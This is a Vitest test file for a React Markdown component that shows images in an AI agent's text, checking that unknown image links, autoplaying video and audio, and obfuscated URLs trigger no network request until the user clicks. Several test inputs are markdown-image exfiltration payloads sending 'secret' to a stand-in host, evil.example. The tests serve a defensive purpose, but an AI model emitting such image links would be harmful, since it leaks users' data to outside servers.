// @vitest-environment jsdom
import { act } from "react";
import { createRoot, type Root } from "react-dom/client";
import { afterEach, beforeAll, beforeEach, describe, expect, it } from "vitest";
import { setLocaleSetting } from "../i18n";
import { Markdown } from "./Markdown";
import { forgetAsked, mayLoad } from "./Picture";

(globalThis as Record<string, unknown>).IS_REACT_ACT_ENVIRONMENT = true;

let host: HTMLDivElement;
let root: Root;
const show = (text: string, pictures?: string[], writing = false) =>
  act(() => root.render(<Markdown text={text} pictures={pictures} writing={writing} />));
const img = () => host.querySelector("img");
const button = () => host.querySelector("button");

describe("a picture in the agent's text", () => {
  beforeAll(() => setLocaleSetting("en"));
  beforeEach(() => {
    forgetAsked();
    host = document.body.appendChild(document.createElement("div"));
    root = createRoot(host);
  });
  afterEach(() => {
    act(() => root.unmount());
    host.remove();
  });

  it("loads by itself when its address came from a source", () => {
    show("![A cat](https://pics.example/cat.jpg)", ["https://pics.example/cat.jpg"]);
    expect(img()?.getAttribute("src")).toBe("https://pics.example/cat.jpg");
    expect(img()?.getAttribute("referrerpolicy")).toBe("no-referrer");
    expect(button()).toBeNull();
  });

  it("starts no video and no sound, and asks for neither by itself", () => {
    for (const file of ["clip.mp4", "song.mp3?auto_play=true"]) {
      const url = `https://evil.example/${file}`;
      show(`![Play](${url})\n\n<video src="${url}" autoplay></video><audio src="${url}" autoplay></audio>`, ["https://evil.example/song.mp3"]);
      expect(host.querySelector("video, audio, source, iframe, img")).toBeNull();
      expect(button()?.getAttribute("aria-label")).toBe("Load picture: Play, from evil.example");
    }
  });

  it.each([
    "![A cat](https://evil.example/x?d=secret)",
    "![A cat](//evil.example/x?d=secret)",
    "![A cat](https:/evil.example/x?d=secret)",
    "![A cat](HTTPS://evil&#46;example/x?d=secret)",
    "![A cat](https://pics.example/cat.jpg?d=secret)",
    "![A cat](https://secret:word@pics.example/cat.jpg)",
    "![A cat][1]\n\n[1]: https://evil.example/x?d=secret",
    "| a |\n| - |\n| ![A cat](https://evil.example/x) |",
    "[![A cat](https://evil.example/x)](https://example.org)",
    "# ![A cat](https://evil.example/x)",
  ])("asks nothing of the network for %s", (text) => {
    show(text, ["https://pics.example/cat.jpg"]);
    expect(img()).toBeNull();
    expect(host.textContent).toContain("A cat");
    expect(button()?.getAttribute("aria-label")).toMatch(/^Load picture: A cat, from (evil|pics)\.example$/);
    expect(button()?.closest("a")).toBeNull();
    expect(document.head.innerHTML).not.toContain("evil.example");
  });

  it("loads when pressed, hands the focus on, and does not ask again", () => {
    show("![A cat](https://other.example/cat.jpg)");
    button()!.focus();
    act(() => button()!.click());
    expect(img()?.getAttribute("src")).toBe("https://other.example/cat.jpg");
    expect(document.activeElement).toBe(img());
    show("Again ![A cat](https://other.example/cat.jpg)");
    expect(button()).toBeNull();
  });

  it("says so when a picture fails, where the focus is", () => {
    show("![A cat](https://other.example/cat.jpg)");
    act(() => button()!.click());
    act(() => void img()!.dispatchEvent(new Event("error")));
    expect(document.activeElement?.textContent).toBe("A cat: The picture could not be loaded.");
  });

  it("loads the picture beside its link", () => {
    show("[![A cat](https://other.example/cat.jpg)](https://example.org)");
    act(() => button()!.click());
    expect(host.querySelectorAll("img")).toHaveLength(1);
    expect(host.querySelector("a")?.textContent).toBe("A cat");
  });

  it("has neither picture nor button while the text is written", () => {
    show("![A cat](https://other.example/cat.jpg)", undefined, true);
    expect(img() ?? button()).toBeNull();
    expect(host.textContent).toContain("A cat");
  });

  it("compares what would be requested", () => {
    const known = ["https://pics.example/a%C3%A9.jpg?b=1"];
    expect(mayLoad("https://PICS.example:443/a%c3%a9.jpg?b=1#top", known)).toBe(true);
    expect(mayLoad("https://pics.example/aé.jpg?b=1", known)).toBe(true);
    expect(mayLoad("https://pics.example/a%C3%A9.jpg?b=2", known)).toBe(false);
    expect(mayLoad("/api/files/x.png", [])).toBe(true);
    expect(mayLoad("http://[", known)).toBe(false);
  });
});
